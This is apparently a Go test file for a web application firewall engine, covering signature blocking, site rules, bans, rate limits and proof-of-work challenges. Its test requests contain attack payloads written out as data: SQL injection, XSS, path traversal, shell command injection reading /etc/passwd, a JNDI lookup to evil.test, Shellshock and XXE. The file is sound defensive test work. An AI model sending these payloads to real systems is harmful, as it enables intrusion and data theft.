package firewall

import (
	"crypto/sha256"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"net/url"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/dwildman86/wildye-firewall/internal/config"
)

func testConfig(t *testing.T, extra string) *config.Config {
	t.Helper()
	c, err := config.Parse([]byte(`{
	  "allow": ["198.51.100.7"],
	  "bans": [{"cidr": "203.0.113.0/24", "reason": "known bad network"}],
	  "rate": {"requests_per_second": 1000, "burst": 1000},
	  "autoban": {"strikes": 3, "window_seconds": 60, "first_ban_minutes": 10},
	  "sites": [{"id": 1, "hosts": ["shop.test", "www.shop.test"], "origins": ["10.0.0.5:443"],
	    "managed": {"enabled": true},
	    "rate": {"requests_per_second": 1000, "burst": 1000}` + extra + `}]
	}`))
	if err != nil {
		t.Fatal(err)
	}
	return c
}

func engine(t *testing.T, cfg *config.Config) *Engine {
	e := NewEngine([]byte("a shared secret for every edge node"))
	if err := e.Load(cfg); err != nil {
		t.Fatal(err)
	}
	return e
}

var visitor = netip.MustParseAddr("192.0.2.10")
var now = time.Date(2027, 1, 4, 12, 0, 0, 0, time.UTC)

func req(method, target string, body string, headers ...string) *http.Request {
	var r *http.Request
	if body != "" {
		r = httptest.NewRequest(method, target, strings.NewReader(body))
		r.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	} else {
		r = httptest.NewRequest(method, target, nil)
	}
	r.Header.Set("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15")
	for i := 0; i+1 < len(headers); i += 2 {
		r.Header.Set(headers[i], headers[i+1])
	}
	return r
}

func TestOrdinaryTrafficPasses(t *testing.T) {
	e := engine(t, testConfig(t, ""))
	for _, r := range []*http.Request{
		req("GET", "https://shop.test/", ""),
		req("GET", "https://shop.test/products/blue-shirt?colour=blue&size=m", ""),
		req("GET", "https://shop.test/search?q=select+a+union+jack+flag", ""),
		req("GET", "https://shop.test/search?q=rock+and+roll+or+jazz", ""),
		req("GET", "https://shop.test/blog/how-to-sleep-better", ""),
		req("POST", "https://shop.test/contact", "name=Sam&message=I+ordered+one+and+it%27s+great.+Delete+my+old+address+please%3B+thanks"),
		req("POST", "https://shop.test/wp-admin/admin-ajax.php", "action=heartbeat&data%5Bwp-refresh-post-lock%5D%5Bpost_id%5D=14"),
		req("GET", "https://www.shop.test/wp-content/themes/shop/style.css?ver=6.5.2", ""),
		req("GET", "https://shop.test/account?redirect=%2Forders%2F12", ""),
	} {
		if d := e.Decide(r, visitor, now); d.Verdict != Pass {
			t.Errorf("%s %s: %s by %s (%s)", r.Method, r.URL, d.Verdict, d.Rule, d.Reason)
		}
	}
}

func TestManagedSetBlocksAttacks(t *testing.T) {
	e := engine(t, testConfig(t, ""))
	cases := map[string]*http.Request{
		"WFW-SQLI-UNION":     req("GET", "https://shop.test/item?id=1%20UNION%20ALL%20SELECT%20password%20FROM%20users", ""),
		"WFW-SQLI-TAUT":      req("GET", "https://shop.test/login?user=admin%27%20OR%201%3D1--", ""),
		"WFW-SQLI-TIME":      req("POST", "https://shop.test/search", "q=1%27+AND+SLEEP(5)--"),
		"WFW-SQLI-SCHEMA":    req("GET", "https://shop.test/x?q=1/**/from/**/information_schema.tables", ""),
		"WFW-XSS-SCRIPT":     req("GET", "https://shop.test/search?q=%253Cscript%253Ealert(1)%253C/script%253E", ""),
		"WFW-XSS-HANDLER":    req("POST", "https://shop.test/comment", "body=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E"),
		"WFW-LFI-TRAVERSAL":  req("GET", "https://shop.test/download?file=../../../../etc/hosts", ""),
		"WFW-PHP-WRAPPER":    req("GET", "https://shop.test/index.php?page=php://filter/convert.base64-encode/resource=index", ""),
		"WFW-RCE-SHELL":      req("GET", "https://shop.test/ping?host=127.0.0.1;cat%20/etc/issue", ""),
		"WFW-RCE-JNDI":       req("GET", "https://shop.test/", "", "X-Api-Version", "${jndi:ldap://evil.test/a}"),
		"WFW-RCE-SHELLSHOCK": req("GET", "https://shop.test/cgi-bin/status", "", "User-Agent", "() { :; }; /bin/bash -c id"),
		"WFW-SENSITIVE":      req("GET", "https://shop.test/.env", ""),
		"WFW-SCANNER":        req("GET", "https://shop.test/", "", "User-Agent", "sqlmap/1.8#stable (https://sqlmap.org)"),
	}
	n := 0
	for want, r := range cases {
		n++
		d := e.Decide(r, netip.AddrFrom4([4]byte{192, 0, 2, byte(100 + n)}), now)
		if d.Verdict != Block {
			t.Errorf("%s: %s (score %d)", want, d.Verdict, d.Score)
			continue
		}
		found := false
		for _, m := range d.Matches {
			found = found || m.ID == want
		}
		if !found {
			t.Errorf("%s: blocked by %v instead", want, d.Matches)
		}
	}
	// XML bodies are read too.
	x := httptest.NewRequest("POST", "https://shop.test/api/import", strings.NewReader(`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/hostname">]><a>&x;</a>`))
	x.Header.Set("Content-Type", "application/xml")
	x.Header.Set("User-Agent", "importer/1.0")
	if d := e.Decide(x, netip.MustParseAddr("192.0.2.250"), now); d.Verdict != Block || d.Rule != "WFW-XXE" {
		t.Errorf("xxe: %s %s", d.Verdict, d.Rule)
	}
}

func TestBodyIsPutBackForTheOrigin(t *testing.T) {
	e := engine(t, testConfig(t, ""))
	r := req("POST", "https://shop.test/contact", "name=Sam&msg=hello")
	e.Decide(r, visitor, now)
	b := new(strings.Builder)
	if _, err := strings.NewReader("").WriteTo(b); err != nil {
		t.Fatal(err)
	}
	buf := make([]byte, 100)
	n, _ := r.Body.Read(buf)
	if got := string(buf[:n]); got != "name=Sam&msg=hello" {
		t.Fatalf("body after inspection: %q", got)
	}
}

func TestExclusionsAndParanoia(t *testing.T) {
	e := engine(t, testConfig(t, `, "managed": {"enabled": true, "exclude": ["WFW-XSS-SCRIPT"]}`))
	if d := e.Decide(req("POST", "https://shop.test/cms/save", "html=%3Cscript%3Etrack()%3C/script%3E"), visitor, now); d.Verdict != Pass {
		t.Fatalf("excluded signature still blocked: %s", d.Rule)
	}
	// A missing User-Agent only counts at paranoia 3, and only for 2 points.
	r := httptest.NewRequest("GET", "https://shop.test/", nil)
	if d := e.Decide(r, visitor, now); d.Verdict != Pass {
		t.Fatalf("no UA at paranoia 1: %s", d.Verdict)
	}
	in := Inspect(r)
	if score, _ := in.Score(3, nil); score != 2 {
		t.Fatalf("no UA at paranoia 3 scores %d", score)
	}
}

func TestSiteRulesInOrder(t *testing.T) {
	e := engine(t, testConfig(t, `, "rules": [
	  {"id": "office", "action": "allow", "ip": ["192.0.2.0/24"], "path_prefix": ["/admin"]},
	  {"id": "no-admin", "description": "admin is office only", "action": "block", "path_prefix": ["/admin"]},
	  {"id": "xmlrpc", "action": "block", "path_regex": "^/xmlrpc\\.php$", "method": ["POST"]},
	  {"id": "bots", "action": "challenge", "user_agent_regex": "(?i)python-requests"},
	  {"id": "login", "action": "rate", "path_prefix": ["/login"], "rate": {"requests_per_second": 0.1, "burst": 2}},
	  {"id": "audit", "action": "log", "header": {"X-Debug": "^1$"}}
	]`))
	other := netip.MustParseAddr("192.0.9.1")
	check := func(r *http.Request, ip netip.Addr, verdict, rule string) {
		t.Helper()
		d := e.Decide(r, ip, now)
		if d.Verdict != verdict || d.Rule != rule {
			t.Errorf("%s %s from %s: got %s/%s, want %s/%s", r.Method, r.URL.Path, ip, d.Verdict, d.Rule, verdict, rule)
		}
	}
	check(req("GET", "https://shop.test/admin/orders", ""), visitor, Pass, "office")
	check(req("GET", "https://shop.test/admin/orders", ""), other, Block, "no-admin")
	check(req("POST", "https://shop.test/xmlrpc.php", "x=1"), other, Block, "xmlrpc")
	check(req("GET", "https://shop.test/xmlrpc.php", ""), other, Pass, "")
	check(req("GET", "https://shop.test/", "", "User-Agent", "python-requests/2.32"), other, Challenged, "bots")
	check(req("POST", "https://shop.test/login", "u=a"), other, Pass, "")
	check(req("POST", "https://shop.test/login", "u=a"), other, Pass, "")
	check(req("POST", "https://shop.test/login", "u=a"), other, RateLimit, "login")
	d := e.Decide(req("GET", "https://shop.test/", "", "X-Debug", "1"), other, now)
	if d.Verdict != Pass || !d.Logged || d.Rule != "audit" {
		t.Errorf("log rule: %+v", d)
	}
}

func TestBansAllowlistAndUnknownHosts(t *testing.T) {
	e := engine(t, testConfig(t, ""))
	if d := e.Decide(req("GET", "https://shop.test/", ""), netip.MustParseAddr("203.0.113.99"), now); d.Verdict != Banned || d.Reason != "known bad network" {
		t.Errorf("banned range: %+v", d)
	}
	if d := e.Decide(req("GET", "https://shop.test/.env", ""), netip.MustParseAddr("198.51.100.7"), now); d.Verdict != Pass {
		t.Errorf("allowlisted address: %s", d.Verdict)
	}
	if d := e.Decide(req("GET", "https://elsewhere.test/", ""), visitor, now); d.Verdict != Unknown || d.Status != 421 {
		t.Errorf("unknown host: %+v", d)
	}
}

func TestRepeatOffendersAreBannedForLongerEachTime(t *testing.T) {
	cfg := testConfig(t, "")
	e := engine(t, cfg)
	var bans []BanEntry
	e.OnBan = func(ip netip.Addr, b BanEntry) { bans = append(bans, b) }
	attacker := netip.MustParseAddr("192.0.2.66")
	at := now
	for i := 0; i < 3; i++ {
		e.Decide(req("GET", "https://shop.test/.env", ""), attacker, at)
	}
	if len(bans) != 1 || bans[0].Until.Sub(at) != 10*time.Minute || bans[0].Reason != "WFW-SENSITIVE" {
		t.Fatalf("first ban: %+v", bans)
	}
	if d := e.Decide(req("GET", "https://shop.test/", ""), attacker, at.Add(time.Minute)); d.Verdict != Banned {
		t.Fatalf("while banned: %s", d.Verdict)
	}
	at = at.Add(11 * time.Minute)
	if d := e.Decide(req("GET", "https://shop.test/", ""), attacker, at); d.Verdict != Pass {
		t.Fatalf("after the ban: %s", d.Verdict)
	}
	for i := 0; i < 3; i++ {
		e.Decide(req("GET", "https://shop.test/.git/config", ""), attacker, at)
	}
	if len(bans) != 2 || bans[1].Until.Sub(at) != 20*time.Minute {
		t.Fatalf("second ban should be twice as long: %+v", bans)
	}
	// A config reload keeps bans earned here.
	if err := e.Load(testConfig(t, "")); err != nil {
		t.Fatal(err)
	}
	if _, ok := e.Bans.Banned(attacker, at.Add(time.Minute)); !ok {
		t.Fatal("reload dropped an autoban")
	}
}

func TestMonitorModeLogsInsteadOfBlocking(t *testing.T) {
	e := engine(t, testConfig(t, `, "mode": "monitor"`))
	d := e.Decide(req("GET", "https://shop.test/.env", ""), visitor, now)
	if d.Verdict != Pass || !d.Logged || !strings.HasPrefix(d.Reason, "monitor: would have block") {
		t.Fatalf("monitor: %+v", d)
	}
	if _, banned := e.Bans.Banned(visitor, now); banned {
		t.Fatal("monitor mode banned someone")
	}
}

func TestRateLimits(t *testing.T) {
	e := engine(t, testConfig(t, `, "rate": {"requests_per_second": 1, "burst": 3}`))
	got := []string{}
	for i := 0; i < 5; i++ {
		got = append(got, e.Decide(req("GET", "https://shop.test/", ""), visitor, now).Verdict)
	}
	if strings.Join(got, ",") != "pass,pass,pass,rate_limited,rate_limited" {
		t.Fatalf("burst of 3: %v", got)
	}
	if d := e.Decide(req("GET", "https://shop.test/", ""), visitor, now.Add(1100*time.Millisecond)); d.Verdict != Pass {
		t.Fatalf("a token a second: %s", d.Verdict)
	}
	if d := e.Decide(req("GET", "https://shop.test/", ""), netip.MustParseAddr("192.0.2.11"), now); d.Verdict != Pass {
		t.Fatalf("another address has its own bucket: %s", d.Verdict)
	}
}

func solve(p Puzzle) string {
	for n := 0; ; n++ {
		s := strconv.Itoa(n)
		if LeadingZeroBits(sha256.Sum256([]byte(p.Seed+s))) >= p.Difficulty {
			return s
		}
	}
}

func TestUnderAttackChallenge(t *testing.T) {
	e := engine(t, testConfig(t, `, "mode": "under_attack", "challenge_skip": ["/api/"]`))
	e.Challenge.Difficulty = 8
	r := req("GET", "https://shop.test/", "")
	if d := e.Decide(r, visitor, now); d.Verdict != Challenged || d.Status != 503 {
		t.Fatalf("first visit: %+v", d)
	}
	if d := e.Decide(req("POST", "https://shop.test/api/webhook", "x=1"), visitor, now); d.Verdict != Pass {
		t.Fatalf("skipped path: %s", d.Verdict)
	}
	p := e.Challenge.NewPuzzle(1, visitor, now)
	nonce := solve(p)
	if e.Challenge.Solved(1, visitor, p.Seed, p.Time, "x"+nonce, now) && LeadingZeroBits(sha256.Sum256([]byte(p.Seed+"x"+nonce))) < 8 {
		t.Fatal("a wrong answer passed")
	}
	if !e.Challenge.Solved(1, visitor, p.Seed, p.Time, nonce, now.Add(time.Second)) {
		t.Fatal("right answer refused")
	}
	if e.Challenge.Solved(2, visitor, p.Seed, p.Time, nonce, now) {
		t.Fatal("a puzzle for one site passed another")
	}
	if e.Challenge.Solved(1, netip.MustParseAddr("198.18.0.1"), p.Seed, p.Time, nonce, now) {
		t.Fatal("a puzzle passed from another network")
	}
	if e.Challenge.Solved(1, visitor, p.Seed, p.Time, nonce, now.Add(11*time.Minute)) {
		t.Fatal("an old puzzle passed")
	}
	cookie, _ := e.Challenge.Cookie(1, visitor, now)
	r = req("GET", "https://shop.test/", "")
	r.AddCookie(&http.Cookie{Name: CookieName, Value: cookie})
	if d := e.Decide(r, visitor, now); d.Verdict != Pass {
		t.Fatalf("with the pass: %s", d.Verdict)
	}
	// The pass works from the same /24, not from elsewhere, and not after it expires.
	if d := e.Decide(r, netip.MustParseAddr("192.0.2.200"), now); d.Verdict != Pass {
		t.Fatalf("same network: %s", d.Verdict)
	}
	if d := e.Decide(r, netip.MustParseAddr("198.18.0.1"), now); d.Verdict != Challenged {
		t.Fatalf("other network: %s", d.Verdict)
	}
	if d := e.Decide(r, visitor, now.Add(2*time.Hour)); d.Verdict != Challenged {
		t.Fatalf("expired pass: %s", d.Verdict)
	}
	// Another edge node with the same secret accepts it.
	other := engine(t, testConfig(t, `, "mode": "under_attack"`))
	if d := other.Decide(r, visitor, now); d.Verdict != Pass {
		t.Fatalf("pass from another node: %s", d.Verdict)
	}
}

func TestFloodSwitchesUnderAttackOnAndOff(t *testing.T) {
	cfg := testConfig(t, `, "attack_auto": {"rps": 50, "seconds": 10, "hold_minutes": 5}`)
	e := engine(t, cfg)
	at := now
	for s := 0; s < 12; s++ {
		for i := 0; i < 60; i++ {
			e.Flood.Hit(1, at.Add(time.Duration(s)*time.Second))
		}
	}
	on, _ := e.Flood.Check(cfg.Sites, at.Add(12*time.Second))
	if len(on) != 1 || on[0] != 1 {
		t.Fatalf("flood not detected: %v", on)
	}
	if attacked, how := e.UnderAttack(&cfg.Sites[0]); !attacked || how != "auto" {
		t.Fatal("site not in attack mode")
	}
	// Quiet again: held for 5 minutes, then off.
	if _, off := e.Flood.Check(cfg.Sites, at.Add(2*time.Minute)); len(off) != 0 {
		t.Fatal("released during the hold")
	}
	if _, off := e.Flood.Check(cfg.Sites, at.Add(6*time.Minute)); len(off) != 1 {
		t.Fatal("not released after the hold")
	}
	// A busy but normal site doesn't trip it.
	for i := 0; i < 400; i++ {
		e.Flood.Hit(1, at.Add(10*time.Minute+time.Duration(i)*25*time.Millisecond))
	}
	if on, _ := e.Flood.Check(cfg.Sites, at.Add(10*time.Minute+11*time.Second)); len(on) != 0 {
		t.Fatal("40 requests a second tripped a 50 limit")
	}
}

func TestConfigIsCheckedWhole(t *testing.T) {
	bad := []string{
		`{"sites": [{"id": 1, "hosts": ["shop.test"], "origins": ["10.0.0.5"]}]}`,
		`{"sites": [{"id": 1, "hosts": ["not a host"], "origins": ["10.0.0.5:443"]}]}`,
		`{"sites": [{"id": 1, "hosts": ["a.test"], "origins": ["10.0.0.5:443"]}, {"id": 2, "hosts": ["A.test"], "origins": ["10.0.0.6:443"]}]}`,
		`{"sites": [{"id": 1, "hosts": ["a.test"], "origins": ["10.0.0.5:443"], "rules": [{"action": "block", "path_regex": "("}]}]}`,
		`{"sites": [{"id": 1, "hosts": ["a.test"], "origins": ["10.0.0.5:443"], "rules": [{"action": "explode", "path_prefix": ["/"]}]}]}`,
		`{"sites": [{"id": 1, "hosts": ["a.test"], "origins": ["10.0.0.5:443"], "rules": [{"action": "block"}]}]}`,
		`{"bans": [{"cidr": "300.1.1.1"}]}`,
		`{"control": {"url": "http://panel.test/edge"}}`,
		`{"unknown_setting": true}`,
	}
	for _, b := range bad {
		if _, err := config.Parse([]byte(b)); err == nil {
			t.Errorf("accepted: %s", b)
		}
	}
	c, err := config.Parse([]byte(`{"sites": [{"id": 1, "hosts": ["Shop.Test.", "*.shop.test"], "origins": ["10.0.0.5:443"]}]}`))
	if err != nil {
		t.Fatal(err)
	}
	if c.SiteFor("shop.test:443") == nil || c.SiteFor("cdn.shop.test") == nil || c.SiteFor("other.test") != nil {
		t.Fatal("host lookup")
	}
	_ = url.Values{}
}

// Field names after a separator ("&id=12", "&cat=3") are not shell commands;
// an encoded "&" inside a value still is.
func TestFormFieldNamesAreNotShellCommands(t *testing.T) {
	for _, r := range []*http.Request{
		req("POST", "https://scouts.test/admin/sections.php", "section=Scouts&id=12&name=Beavers+%26+Cubs&php=8.3&sh=1", "Content-Type", "application/x-www-form-urlencoded"),
		req("GET", "https://shop.test/list?page=2&cat=5&id=9", ""),
	} {
		if _, m := Inspect(r).Score(4, nil); len(m) > 0 {
			t.Fatalf("%s %s: %v", r.Method, r.URL, m)
		}
	}
	for _, r := range []*http.Request{
		req("POST", "https://shop.test/ping", "host=127.0.0.1%26id", "Content-Type", "application/x-www-form-urlencoded"),
		req("POST", "https://shop.test/ping", "host=x;cat+/etc/passwd&go=1", "Content-Type", "application/x-www-form-urlencoded"),
		req("GET", "https://shop.test/ping?host=127.0.0.1|whoami", ""),
	} {
		_, m := Inspect(r).Score(1, nil)
		caught := false
		for _, x := range m {
			caught = caught || x.ID == "WFW-RCE-SHELL"
		}
		if !caught {
			t.Fatalf("%s %s: not caught: %v", r.Method, r.URL, m)
		}
	}
}
